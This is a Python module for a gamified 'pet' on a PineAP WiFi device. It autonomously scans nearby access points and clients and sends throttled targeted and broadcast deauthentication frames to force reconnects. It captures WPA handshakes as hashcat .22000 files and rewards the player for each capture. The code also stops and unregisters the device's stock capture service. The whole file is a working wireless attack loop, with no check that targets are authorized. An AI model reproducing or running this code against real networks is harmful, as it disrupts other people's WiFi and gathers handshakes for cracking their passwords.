"""Pwnagotchi-style autonomous WiFi handshake hunter for Cinder Pet.

Uses the Pager's native PineAP stack:

* starts ``pineapd`` with ``--handshakes=true`` on ``wlan1mon``
* polls ``_pineap RECON APS/CLIENTS`` for nearby access points and clients
* hops channels with ``_pineap EXAMINE CHANNEL/BSSID``
* sends throttled targeted deauths with ``_pineap DEAUTH`` and falls back to a
  bounded broadcast deauth for an AP with no known clients
* watches ``/root/loot/handshakes`` for new full ``.22000`` captures while
  leaving partial captures on disk and keeping attacking that AP
* records full captures as events so Cinder Pet can reward the player

Only the Python standard library is used (python3-light compatible).
"""

from __future__ import annotations

import json
import os
import re
import subprocess
import threading
import time

DEFAULT_HANDSHAKE_DIR = "/root/loot/handshakes"
DEFAULT_IFACE = "wlan1mon"
DEFAULT_PINEAPD = "/usr/sbin/pineapd"
DEFAULT_PINEAP = "_pineap"
DEFAULT_INIT = "/etc/init.d/pineapd"
MAC_HEX_RE = re.compile(r"[0-9a-fA-F]{12}")
WPA_RE = re.compile(r"^WPA\*")


def normalize_mac(value) -> str:
    """Return aa:bb:cc:dd:ee:ff for MACs in common formats, else ''."""
    if value is None:
        return ""
    raw = re.sub(r"[^0-9a-fA-F]", "", str(value))
    if len(raw) != 12:
        return ""
    raw = raw.lower()
    return ":".join(raw[i:i + 2] for i in range(0, 12, 2))


def parse_handshake_file(path: str) -> dict:
    """Parse the AP/client/ESSID fields from a hashcat .22000 capture."""
    info = {
        "file": str(path),
        "name": os.path.basename(str(path)),
        "ap": "",
        "client": "",
        "ssid": "",
    }
    try:
        with open(path, "r", encoding="utf-8", errors="replace") as handle:
            for line in handle:
                if not WPA_RE.match(line.strip()):
                    continue
                parts = line.strip().split("*")
                if len(parts) < 6:
                    continue
                ap = normalize_mac(parts[3])
                client = normalize_mac(parts[4])
                ssid = ""
                try:
                    ssid = bytes.fromhex(parts[5]).decode("utf-8", "replace")
                except (ValueError, TypeError):
                    ssid = ""
                if ap:
                    info["ap"] = ap
                    info["client"] = client
                    info["ssid"] = ssid
                    break
    except OSError:
        pass
    if not info["ap"]:
        match = MAC_HEX_RE.search(info["name"].replace(":", "").replace("-", ""))
        if match:
            info["ap"] = normalize_mac(match.group(0))
    return info


def parse_recon_aps(data) -> list[dict]:
    """Normalize `_pineap RECON APS format=json` rows."""
    rows = data if isinstance(data, list) else (
        data.get("aps", []) if isinstance(data, dict) else [])
    out: list[dict] = []
    for row in rows:
        if not isinstance(row, dict):
            continue
        mac = normalize_mac(row.get("mac") or row.get("bssid") or
                            row.get("ap"))
        if not mac:
            continue
        ssid = ""
        channel = 0
        encryption = ""
        beacon = row.get("beacon")
        if isinstance(beacon, dict):
            for value in beacon.values():
                if not isinstance(value, dict):
                    continue
                if not ssid:
                    ssid = str(value.get("ssid") or "")
                if not channel:
                    for key in ("channel", "chan"):
                        try:
                            channel = int(value.get(key) or 0)
                        except (TypeError, ValueError):
                            channel = 0
                        if channel:
                            break
                if not encryption:
                    encryption = str(value.get("encryption") or
                                     value.get("enc") or "")
                if ssid or channel:
                    break
        if not ssid:
            ssid = str(row.get("ssid") or row.get("hostname") or "")
        if not channel:
            for key in ("channel", "chan"):
                try:
                    channel = int(row.get(key) or 0)
                except (TypeError, ValueError):
                    channel = 0
                if channel:
                    break
        if not channel:
            freq = row.get("freq") or row.get("frequency")
            try:
                freq = int(freq or 0)
            except (TypeError, ValueError):
                freq = 0
            if 2412 <= freq <= 2484:
                channel = (freq - 2407) // 5
            elif 5000 <= freq < 5925:
                channel = (freq - 5000) // 5
            elif 5950 <= freq <= 7125:
                channel = (freq - 5950) // 5
        try:
            rssi = int(row.get("signal", row.get("rssi", -100)))
        except (TypeError, ValueError):
            rssi = -100
        out.append({
            "mac": mac.upper(),
            "ssid": ssid,
            "hostname": ssid,
            "channel": int(channel or 0),
            "rssi": rssi,
            "encryption": encryption,
        })
    return out


def parse_recon_clients(data) -> list[dict]:
    """Normalize `_pineap RECON CLIENTS format=json` rows."""
    rows = data if isinstance(data, list) else (
        data.get("clients", []) if isinstance(data, dict) else [])
    out: list[dict] = []
    for row in rows:
        if not isinstance(row, dict):
            continue
        mac = normalize_mac(row.get("mac") or row.get("client") or
                            row.get("station") or row.get("sta"))
        if not mac:
            continue
        ap = normalize_mac(row.get("ap_mac") or row.get("bssid") or
                           row.get("ap") or row.get("associated"))
        try:
            channel = int(row.get("channel") or row.get("chan") or 0)
        except (TypeError, ValueError):
            channel = 0
        try:
            rssi = int(row.get("signal", row.get("rssi", -100)))
        except (TypeError, ValueError):
            rssi = -100
        out.append({"mac": mac.upper(), "ap": ap.upper() if ap else "",
                    "channel": channel, "rssi": rssi})
    return out


class HuntEngine:
    """Autonomous Pwnagotchi-like capture loop using native PineAP."""

    def __init__(self, handshake_dir=None, iface=None, run=None, popen=None,
                 iface_exists=None, clock=None, delay=None,
                 pineapd_path=DEFAULT_PINEAPD, pineap_cmd=DEFAULT_PINEAP,
                 init_script=DEFAULT_INIT,
                 recon_interval=3.0, handshake_interval=1.0,
                 recon_time=4.0, channel_settle=0.4,
                 throttle_a=0.8, throttle_d=1.0,
                 hop_time=4.0, idle_time=1.5, max_interactions=3,
                 history_ttl=120.0, max_aps_per_channel=16):
        self.handshake_dir = (handshake_dir or
                              os.environ.get("CINDER_PET_HANDSHAKES") or
                              DEFAULT_HANDSHAKE_DIR)
        self.iface = (iface or os.environ.get("CINDER_PET_HUNT_IFACE") or
                      DEFAULT_IFACE)
        self.pineapd_path = pineapd_path
        self.pineap_cmd = pineap_cmd
        self.init_script = init_script
        self.recon_interval = float(recon_interval)
        self.handshake_interval = float(handshake_interval)
        self.recon_time = float(recon_time)
        self.channel_settle = float(channel_settle)
        self.throttle_a = float(throttle_a)
        self.throttle_d = float(throttle_d)
        self.hop_time = float(hop_time)
        self.idle_time = float(idle_time)
        self.max_interactions = max(1, int(max_interactions))
        self.history_ttl = max(1.0, float(history_ttl))
        self.max_aps_per_channel = max(1, int(max_aps_per_channel))
        self._run_fn = run or self._default_run
        self._popen_fn = popen or self._default_popen
        self._iface_exists = iface_exists or self._default_iface_exists
        self._clock = clock or time.monotonic
        self._delay = delay or time.sleep
        self._lock = threading.RLock()
        self._stop = threading.Event()
        self._threads: list[threading.Thread] = []
        self._owned_proc = None
        self.running = False
        self.error = ""
        self._epoch = 0
        self._deauths = 0
        self._associations = 0
        self._session_handshakes = 0
        self._total_handshakes = 0
        self._partials = 0
        self._aps: dict[str, dict] = {}
        self._clients: dict[str, dict[str, dict]] = {}
        self._clients_seen: set[str] = set()
        self._interactions: dict[str, tuple[int, float]] = {}
        self._known_files: set[str] = set()
        self._captured_aps: set[str] = set()
        self._partial_aps: set[str] = set()
        self._learned_essids: dict[str, str] = {}
        self._target: dict | None = None
        self._target_deauth = True
        self._captures: list[dict] = []
        self._last_capture: dict | None = None
        self._events: list[dict] = []
        self._current_channel = 0
        self._current_band = "*"
        self._activity = "stopped"
        self._last_action = ""
        self._started_at = 0.0
        self._scan_existing_handshakes()

    # -- system adapters -------------------------------------------------
    @staticmethod
    def _default_run(argv, timeout=10):
        try:
            proc = subprocess.run(
                argv, stdout=subprocess.PIPE, stderr=subprocess.PIPE,
                text=True, errors="replace", timeout=timeout, check=False)
            return proc.returncode, proc.stdout or "", proc.stderr or ""
        except FileNotFoundError:
            return 127, "", "%s: not found" % argv[0]
        except subprocess.TimeoutExpired:
            return 124, "", "%s: timed out" % argv[0]
        except OSError as exc:
            return 126, "", str(exc)

    @staticmethod
    def _default_popen(argv, **kwargs):
        return subprocess.Popen(
            argv, stdout=kwargs.get("stdout", subprocess.DEVNULL),
            stderr=kwargs.get("stderr", subprocess.DEVNULL),
            stdin=subprocess.DEVNULL)

    def _default_iface_exists(self, name):
        return os.path.isdir(os.path.join("/sys/class/net", str(name)))

    def _run(self, argv, timeout=10):
        try:
            result = self._run_fn(list(argv), timeout=timeout)
            if isinstance(result, tuple):
                rc, out, err = (list(result) + ["", ""])[:3]
                return int(rc), str(out or ""), str(err or "")
        except Exception as exc:
            return 126, "", str(exc)
        return 1, "", "invalid command runner result"

    def _popen(self, argv):
        try:
            return self._popen_fn(
                list(argv), stdout=subprocess.DEVNULL,
                stderr=subprocess.DEVNULL)
        except Exception as exc:
            self.error = "pineapd start: %s" % exc
            return None

    def _pineap(self, args, timeout=8):
        return self._run([self.pineap_cmd] + list(args), timeout=timeout)

    @staticmethod
    def _parse_json(out: str, err: str):
        for text in (out, err):
            text = (text or "").strip()
            if not text:
                continue
            try:
                return json.loads(text)
            except ValueError:
                pass
            for opener, closer in (("[", "]"), ("{", "}")):
                start = text.find(opener)
                end = text.rfind(closer)
                if start != -1 and end > start:
                    try:
                        return json.loads(text[start:end + 1])
                    except ValueError:
                        continue
        return None

    def _pineap_json(self, args, timeout=8):
        _rc, out, err = self._pineap(args, timeout=timeout)
        return self._parse_json(out, err)

    # -- events/status ---------------------------------------------------
    def _emit(self, event_type: str, **data) -> None:
        event = {"type": event_type, "at": self._clock()}
        event.update(data)
        with self._lock:
            self._events.append(event)
            if len(self._events) > 200:
                self._events = self._events[-200:]

    def drain_events(self) -> list[dict]:
        with self._lock:
            events = list(self._events)
            self._events = []
            return events

    def status(self) -> dict:
        with self._lock:
            now = self._clock()
            uptime = max(0, int(now - self._started_at)) if self._started_at else 0
            last = dict(self._last_capture) if self._last_capture else None
            recent = [dict(row) for row in self._captures[-3:]]
            data = {
                "running": self.running,
                "iface": self.iface,
                "channel": self._current_channel,
                "band": self._current_band,
                "aps": len(self._aps),
                "clients": len(self._clients_seen),
                "handshakes": self._session_handshakes,
                "handshakes_total": self._total_handshakes,
                "partials": self._partials,
                "epoch": self._epoch,
                "deauths": self._deauths,
                "associations": self._associations,
                "uptime": uptime,
                "last_capture": last,
                "captures": recent,
                "error": self.error,
                "state": self._activity,
                "last_action": self._last_action,
                "handshake_dir": self.handshake_dir,
                "target_mac": (self._target or {}).get("mac", ""),
                "target_ssid": (self._target or {}).get("ssid", ""),
                "target_mode": ("" if not self._target else
                                ("hunt" if self._target_deauth else "watch")),
            }
        return data

    # -- handshake files -------------------------------------------------
    def _scan_existing_handshakes(self) -> None:
        self._known_files = set()
        self._captured_aps = set()
        self._partial_aps = set()
        self._learned_essids = {}
        self._total_handshakes = 0
        self._partials = 0
        try:
            names = sorted(os.listdir(self.handshake_dir))
        except OSError:
            return
        for name in names:
            if not name.endswith(".22000"):
                continue
            path = os.path.join(self.handshake_dir, name)
            if not os.path.isfile(path):
                continue
            self._known_files.add(path)
            info = parse_handshake_file(path)
            ap = info["ap"].lower()
            if "_partial" in name.lower():
                self._partials += 1
                if ap:
                    self._partial_aps.add(ap)
                    if info["ssid"]:
                        self._learned_essids[ap] = info["ssid"]
                continue
            self._total_handshakes += 1
            if ap:
                self._captured_aps.add(ap)
                self._partial_aps.discard(ap)
                if info["ssid"]:
                    self._learned_essids[ap] = info["ssid"]
        # Backfill ESSIDs for already-known APs after restart.
        for key, ap in self._aps.items():
            if not ap.get("ssid") and key in self._learned_essids:
                ap["ssid"] = self._learned_essids[key]
                ap["hostname"] = ap["ssid"]

    def check_handshakes(self) -> int:
        try:
            names = sorted(os.listdir(self.handshake_dir))
        except OSError:
            return 0
        new_count = 0
        for name in names:
            if not name.endswith(".22000"):
                continue
            path = os.path.join(self.handshake_dir, name)
            if not os.path.isfile(path):
                continue
            with self._lock:
                if path in self._known_files:
                    continue
                self._known_files.add(path)
            info = parse_handshake_file(path)
            ap_key = info["ap"].lower()
            if "_partial" in name.lower():
                with self._lock:
                    self._partials += 1
                    if ap_key:
                        self._partial_aps.add(ap_key)
                        if info["ssid"]:
                            self._learned_essids[ap_key] = info["ssid"]
                continue
            cleared_target = False
            with self._lock:
                self._total_handshakes += 1
                self._session_handshakes += 1
                if ap_key:
                    self._captured_aps.add(ap_key)
                    self._partial_aps.discard(ap_key)
                    if info["ssid"]:
                        self._learned_essids[ap_key] = info["ssid"]
                    if ap_key in self._aps and info["ssid"]:
                        self._aps[ap_key]["ssid"] = info["ssid"]
                        self._aps[ap_key]["hostname"] = info["ssid"]
                    if (self._target and
                            normalize_mac(self._target.get("mac", "")).lower()
                            == ap_key):
                        self._target = None
                        self._target_deauth = True
                        cleared_target = True
                info["at"] = self._clock()
                self._captures.append(info)
                self._captures = self._captures[-5:]
                self._last_capture = info
            self._emit("handshake", **info)
            if cleared_target:
                self._emit("target_cleared", ap=info.get("ap", ""))
            new_count += 1
        return new_count

    def _has_handshake(self, mac: str) -> bool:
        key = normalize_mac(mac)
        if not key:
            return False
        with self._lock:
            return key in self._captured_aps

    # -- recon -----------------------------------------------------------
    def refresh_aps(self) -> int:
        data = self._pineap_json(
            ["RECON", "APS", "format=json", "limit=100"])
        if data is None:
            return len(self._aps)
        parsed = parse_recon_aps(data)
        now = self._clock()
        with self._lock:
            updated: dict[str, dict] = {}
            for row in parsed:
                key = row["mac"].lower()
                if not row["ssid"]:
                    row["ssid"] = self._learned_essids.get(key, "")
                    row["hostname"] = row["ssid"]
                row["last_seen"] = now
                updated[key] = row
            self._aps = updated
            return len(updated)

    def refresh_clients(self) -> int:
        data = self._pineap_json(
            ["RECON", "CLIENTS", "format=json", "limit=100"])
        if data is None:
            return len(self._clients_seen)
        rows = parse_recon_clients(data)
        by_ap: dict[str, dict[str, dict]] = {}
        seen: set[str] = set()
        with self._lock:
            ap_channels = {key: ap.get("channel", 0)
                           for key, ap in self._aps.items()}
        for row in rows:
            mac = row["mac"]
            seen.add(mac.lower())
            ap = row["ap"]
            if not ap:
                continue
            ap_key = ap.lower()
            channel = row["channel"] or ap_channels.get(ap_key, 0)
            row["channel"] = channel
            by_ap.setdefault(ap_key, {})[mac.lower()] = row
        with self._lock:
            self._clients = by_ap
            self._clients_seen = seen
        return len(seen)

    def _clients_for_ap(self, mac: str) -> list[dict]:
        key = normalize_mac(mac)
        with self._lock:
            rows = list(self._clients.get(key, {}).values())
        rows.sort(key=lambda row: row.get("rssi", -100), reverse=True)
        return rows

    @staticmethod
    def _band_for(channel: int) -> str:
        if channel <= 0:
            return "?"
        return "2G" if channel <= 14 else ("5G" if channel <= 177 else "6G")

    def snapshot_aps(self) -> list[dict]:
        """Return a sorted snapshot of discovered APs for the WiFi screen."""
        with self._lock:
            target_mac = normalize_mac(
                (self._target or {}).get("mac", "")).lower()
            items: list[dict] = []
            for key, ap in self._aps.items():
                mac = str(ap.get("mac") or key).upper()
                ssid = str(ap.get("ssid") or ap.get("hostname") or "")
                channel = int(ap.get("channel") or 0)
                try:
                    rssi = int(ap.get("rssi", -100))
                except (TypeError, ValueError):
                    rssi = -100
                clients = [dict(row) for row in
                           self._clients.get(key, {}).values()]
                clients.sort(key=lambda row: row.get("rssi", -100),
                             reverse=True)
                items.append({
                    "mac": mac,
                    "ssid": ssid,
                    "channel": channel,
                    "band": self._band_for(channel),
                    "rssi": rssi,
                    "encryption": str(ap.get("encryption") or ""),
                    "handshake": key in self._captured_aps,
                    "partial": key in self._partial_aps,
                    "target": key == target_mac,
                    "clients": clients,
                    "client_count": len(clients),
                    "last_seen": ap.get("last_seen", 0),
                })
        items.sort(key=lambda row: (row["rssi"], row["ssid"]), reverse=True)
        return items

    def snapshot_clients(self, ap_mac: str) -> list[dict]:
        return self._clients_for_ap(ap_mac)

    def handshake_info(self, ap_mac: str) -> list[dict]:
        """List all .22000 files matching one AP (full and partial)."""
        key = normalize_mac(ap_mac).lower()
        rows: list[dict] = []
        if not key:
            return rows
        try:
            names = sorted(os.listdir(self.handshake_dir))
        except OSError:
            return rows
        for name in names:
            if not name.endswith(".22000"):
                continue
            path = os.path.join(self.handshake_dir, name)
            if not os.path.isfile(path):
                continue
            info = parse_handshake_file(path)
            if info["ap"].lower() != key:
                continue
            info["partial"] = "_partial" in name.lower()
            info["path"] = path
            rows.append(info)
        return rows

    def set_target(self, ap, deauth: bool = True) -> bool:
        """Lock hunting onto one AP (or watch it without deauth)."""
        if isinstance(ap, dict):
            mac = normalize_mac(ap.get("mac") or ap.get("bssid"))
            ssid = str(ap.get("ssid") or ap.get("hostname") or "")
            try:
                channel = int(ap.get("channel") or 0)
            except (TypeError, ValueError):
                channel = 0
            try:
                rssi = int(ap.get("rssi", -100))
            except (TypeError, ValueError):
                rssi = -100
        else:
            mac = normalize_mac(ap)
            ssid = ""
            channel = 0
            rssi = -100
        if not mac:
            return False
        key = mac.lower()
        with self._lock:
            known = self._aps.get(key)
            if known:
                ssid = ssid or str(known.get("ssid") or "")
                channel = channel or int(known.get("channel") or 0)
                rssi = int(known.get("rssi", rssi))
            self._target = {
                "mac": mac.upper(), "ssid": ssid, "channel": channel,
                "rssi": rssi, "hostname": ssid,
            }
            self._target_deauth = bool(deauth)
            self._activity = "attack" if deauth else "watch"
            self._last_action = ("%s %s" %
                                 ("target" if deauth else "watch",
                                  ssid or mac.upper()))
        self._emit("target", ap=mac.upper(), ssid=ssid,
                   mode="hunt" if deauth else "watch")
        return True

    def clear_target(self) -> bool:
        with self._lock:
            had = self._target is not None
            self._target = None
            self._target_deauth = True
        if had:
            self._emit("target_cleared")
        return had

    def targeted_deauth(self, ap_mac: str, client_mac: str = "",
                        count: int = 5, interval: float = 0.25) -> int:
        """Send an immediate bounded deauth burst to one AP/client."""
        mac = normalize_mac(ap_mac)
        if not mac:
            return 0
        key = mac.lower()
        with self._lock:
            ap = dict(self._aps.get(key) or {})
            if not ap and self._target:
                target_key = normalize_mac(self._target.get("mac", "")).lower()
                if target_key == key:
                    ap = dict(self._target)
            if not ap:
                ap = {"mac": mac.upper(), "ssid": "", "channel": 0}
            else:
                ap["mac"] = str(ap.get("mac") or mac).upper()
        channel = int(ap.get("channel") or self._current_channel or 1)
        client = normalize_mac(client_mac)
        if client:
            client = client.upper()
            broadcast = False
        else:
            client = "FF:FF:FF:FF:FF:FF"
            broadcast = True
        sent = 0
        for _ in range(max(1, min(50, int(count)))):
            if self._stop.is_set():
                break
            self._deauth(ap, client, channel, broadcast=broadcast)
            sent += 1
            if interval > 0 and self._wait(interval):
                break
        return sent

    # -- attack helpers --------------------------------------------------
    def _can_interact(self, who: str) -> bool:
        key = str(who).lower()
        now = self._clock()
        with self._lock:
            count, last = self._interactions.get(key, (0, 0.0))
            if last and now - last > self.history_ttl:
                count = 0
            return count < self.max_interactions

    def _record_interaction(self, who: str) -> None:
        key = str(who).lower()
        now = self._clock()
        with self._lock:
            count, last = self._interactions.get(key, (0, 0.0))
            if last and now - last > self.history_ttl:
                count = 0
            self._interactions[key] = (count + 1, now)

    def _wait(self, seconds: float) -> bool:
        if seconds <= 0:
            return self._stop.is_set()
        return self._stop.wait(seconds)

    def _set_channel(self, channel: int) -> None:
        self._pineap(["EXAMINE", "CHANNEL", str(channel), "300"])
        with self._lock:
            self._current_channel = int(channel)
            if channel <= 14:
                self._current_band = "2G"
            elif channel <= 177:
                self._current_band = "5G"
            else:
                self._current_band = "6G"
        self._emit("channel", channel=int(channel))

    def _clear_focus(self) -> None:
        self._pineap(["EXAMINE", "CANCEL"])
        with self._lock:
            self._current_channel = 0
            self._current_band = "*"

    def _associate(self, ap: dict, watch_only: bool = False) -> None:
        self._pineap(["EXAMINE", "BSSID", ap["mac"], "300"])
        with self._lock:
            self._associations += 1
            if ap.get("channel"):
                self._current_channel = int(ap["channel"])
                ch = self._current_channel
                self._current_band = ("2G" if ch <= 14 else
                                      ("5G" if ch <= 177 else "6G"))
            self._activity = "watch" if watch_only else "attack"
            self._last_action = ("%s %s" %
                                 ("watch" if watch_only else "assoc",
                                  ap.get("ssid") or ap["mac"]))
        self._emit("assoc", ap=ap["mac"], ssid=ap.get("ssid", ""),
                   channel=ap.get("channel", 0))

    def _deauth(self, ap: dict, client_mac: str, channel: int,
                broadcast: bool = False) -> None:
        self._pineap([
            "DEAUTH", ap["mac"], client_mac, str(int(channel or 1))
        ])
        with self._lock:
            self._deauths += 1
            self._activity = "attack"
            self._last_action = ("broadcast deauth %s" %
                                 (ap.get("ssid") or ap["mac"]) if broadcast
                                 else "deauth %s" % (ap.get("ssid") or ap["mac"]))
        self._emit("deauth", ap=ap["mac"], client=client_mac,
                   ssid=ap.get("ssid", ""), channel=channel,
                   broadcast=bool(broadcast))

    def run_epoch(self) -> tuple[int, int]:
        """One Pwnagotchi epoch: pick channels, associate, deauth, wait."""
        if not self._aps:
            self.refresh_aps()
            self.refresh_clients()
        with self._lock:
            target = dict(self._target) if self._target else None
            watch_only = bool(target and not self._target_deauth)
            if target:
                key = normalize_mac(target.get("mac", "")).lower()
                row = dict(self._aps.get(key) or target)
                row["mac"] = str(row.get("mac") or target.get("mac") or "").upper()
                row["ssid"] = row.get("ssid") or target.get("ssid") or ""
                row["hostname"] = row["ssid"]
                if not row.get("channel"):
                    row["channel"] = int(target.get("channel") or 0)
                aps = [row]
            else:
                aps = [dict(row) for row in self._aps.values()]
        if not aps:
            self._clear_focus()
            self._activity = "recon"
            self._last_action = "recon: no APs"
            return 0, 0
        available = [ap for ap in aps if not self._has_handshake(ap["mac"])]
        if not available:
            self._clear_focus()
            self._activity = "done"
            self._last_action = ("target captured" if target else
                                 "all APs captured")
            return 0, 0
        grouped: dict[int, list[dict]] = {}
        for ap in available:
            channel = int(ap.get("channel") or 0)
            if channel > 0:
                grouped.setdefault(channel, []).append(ap)
        if not grouped:
            self._clear_focus()
            self._activity = "recon"
            self._last_action = "recon: no channels"
            return 0, 0
        channels = sorted(grouped, key=lambda ch: (-len(grouped[ch]), ch))
        total_assoc = 0
        total_deauth = 0
        for channel in channels:
            if self._stop.is_set() or not self.running:
                break
            self._set_channel(channel)
            self._activity = "scan"
            self._last_action = "channel %d" % channel
            if self._wait(self.channel_settle):
                break
            rows = sorted(grouped[channel],
                          key=lambda ap: ap.get("rssi", -100), reverse=True)
            for ap in rows[:self.max_aps_per_channel]:
                if self._stop.is_set() or not self.running:
                    break
                if self._has_handshake(ap["mac"]):
                    continue
                if not watch_only and not self._can_interact(ap["mac"]):
                    continue
                self._associate(ap, watch_only=watch_only)
                if not watch_only:
                    self._record_interaction(ap["mac"])
                total_assoc += 1
                if self._wait(self.throttle_a):
                    break
                if self._stop.is_set() or not self.running:
                    break
                if watch_only:
                    continue
                clients = self._clients_for_ap(ap["mac"])
                if clients:
                    for client in clients[:3]:
                        if self._stop.is_set() or not self.running:
                            break
                        if self._has_handshake(ap["mac"]):
                            break
                        client_mac = client["mac"]
                        if not self._can_interact(client_mac):
                            continue
                        self._record_interaction(client_mac)
                        self._deauth(ap, client_mac,
                                     client.get("channel") or channel)
                        total_deauth += 1
                        if self._wait(self.throttle_d):
                            break
                else:
                    # Bounded broadcast fallback when PineAP has no client map
                    # for this AP yet. It nudges clients to reconnect so the
                    # association/handshake is captured by pineapd.
                    self._deauth(ap, "FF:FF:FF:FF:FF:FF", channel,
                                 broadcast=True)
                    total_deauth += 1
                    if self._wait(self.throttle_d):
                        break
            if self._stop.is_set() or not self.running:
                break
            self._wait(self.hop_time)
        self._clear_focus()
        self._activity = "recon"
        self._last_action = "hop complete"
        return total_assoc, total_deauth

    # -- pineapd/lifecycle ----------------------------------------------
    def _pineapd_args(self) -> list[str]:
        path = self.handshake_dir.rstrip("/") + "/"
        return [
            "--recon=true",
            "--reconpath", "/root/recon/",
            "--reconname", "pager",
            "--handshakepath", path,
            "--handshakes=true",
            "--partialhandshakes=true",
            "--interface", self.iface,
            "--band", "%s:2,5,6" % self.iface,
            "--type", "%s:max" % self.iface,
            "--hop", "%s:fast" % self.iface,
            "--primary", self.iface,
            "--inject", self.iface,
        ]

    def _ensure_pineapd(self) -> bool:
        _rc, out, err = self._run(["pgrep", "-a", "pineapd"], timeout=3)
        lines = [line.strip() for line in (out + "\n" + err).splitlines()
                 if line.strip()]
        if any("--handshakes=true" in line for line in lines):
            self._owned_proc = None
            return True
        # Stop the stock service and remove it from procd so it cannot spawn
        # a second pineapd without handshake capture beside ours.
        if self.init_script:
            self._run([self.init_script, "stop"], timeout=8)
        self._run(["ubus", "call", "service", "delete",
                   '{"name":"pineapd"}'], timeout=5)
        self._run(["killall", "pineapd"], timeout=5)
        self._delay(0.4)
        self._run(["killall", "-9", "pineapd"], timeout=5)
        proc = self._popen([self.pineapd_path] + self._pineapd_args())
        if proc is None:
            return False
        self._owned_proc = proc
        self._delay(0.5)
        try:
            code = proc.poll()
        except Exception:
            code = None
        if code is not None:
            self._owned_proc = None
            self.error = "pineapd exited (%s)" % code
            return False
        return True

    def start(self, start_threads: bool = True) -> bool:
        with self._lock:
            if self.running:
                return True
            self.error = ""
            if not self._iface_exists(self.iface):
                self.error = "%s not found" % self.iface
                self._activity = "error"
                self._last_action = self.error
                return False
            try:
                os.makedirs(self.handshake_dir, exist_ok=True)
            except OSError as exc:
                self.error = "handshake dir: %s" % exc
                self._activity = "error"
                return False
            self._stop = threading.Event()
            self._scan_existing_handshakes()
            if not self._ensure_pineapd():
                self.error = self.error or "pineapd failed to start"
                self._activity = "error"
                return False
            self._epoch = 0
            self._deauths = 0
            self._associations = 0
            self._session_handshakes = 0
            self._captures = []
            self._last_capture = None
            self._events = []
            self._aps = {}
            self._clients = {}
            self._clients_seen = set()
            self._interactions = {}
            self._target = None
            self._target_deauth = True
            self._current_channel = 0
            self._current_band = "*"
            self._started_at = self._clock()
            self._activity = "recon"
            self._last_action = "starting hunt"
            self.running = True
            self._pineap(["EXAMINE", "CANCEL"])
        if start_threads:
            self._threads = [
                threading.Thread(target=self._recon_loop,
                                 name="cinder-hunt-recon", daemon=True),
                threading.Thread(target=self._hunt_loop,
                                 name="cinder-hunt-loop", daemon=True),
                threading.Thread(target=self._handshake_loop,
                                 name="cinder-hunt-handshakes", daemon=True),
            ]
            for thread in self._threads:
                thread.start()
        self._emit("start")
        return True

    def _recon_loop(self) -> None:
        while not self._stop.is_set():
            try:
                self.refresh_aps()
                self.refresh_clients()
            except Exception as exc:
                with self._lock:
                    self.error = "recon: %s" % exc
            self._stop.wait(self.recon_interval)

    def _handshake_loop(self) -> None:
        while not self._stop.is_set():
            try:
                self.check_handshakes()
            except Exception as exc:
                with self._lock:
                    self.error = "handshakes: %s" % exc
            self._stop.wait(self.handshake_interval)

    def _hunt_loop(self) -> None:
        while not self._stop.is_set():
            try:
                with self._lock:
                    self._epoch += 1
                    epoch = self._epoch
                self._clear_focus()
                with self._lock:
                    self._activity = "recon"
                    self._last_action = "recon epoch %d" % epoch
                if self._wait(self.recon_time):
                    break
                self.refresh_aps()
                self.refresh_clients()
                self.run_epoch()
                if self._wait(self.idle_time):
                    break
            except Exception as exc:
                with self._lock:
                    self.error = "hunt: %s" % exc
                self._emit("error", message=self.error)
                self._wait(2.0)

    def stop(self) -> None:
        with self._lock:
            was_running = self.running
            self.running = False
            self._stop.set()
            threads = list(self._threads)
            self._threads = []
            proc = self._owned_proc
            self._owned_proc = None
        current = threading.current_thread()
        for thread in threads:
            if thread is not current:
                try:
                    thread.join(timeout=2.5)
                except RuntimeError:
                    pass
        if was_running:
            try:
                self._pineap(["EXAMINE", "CANCEL"], timeout=4)
            except Exception:
                pass
        if proc is not None:
            try:
                proc.terminate()
            except Exception:
                pass
            try:
                proc.wait(timeout=3)
            except Exception:
                try:
                    proc.kill()
                except Exception:
                    pass
                try:
                    proc.wait(timeout=1)
                except Exception:
                    pass
        with self._lock:
            self._activity = "stopped"
            self._current_channel = 0
            self._current_band = "*"
            self._last_action = "hunt stopped"
            self._target = None
            self._target_deauth = True
        self._emit("stop")
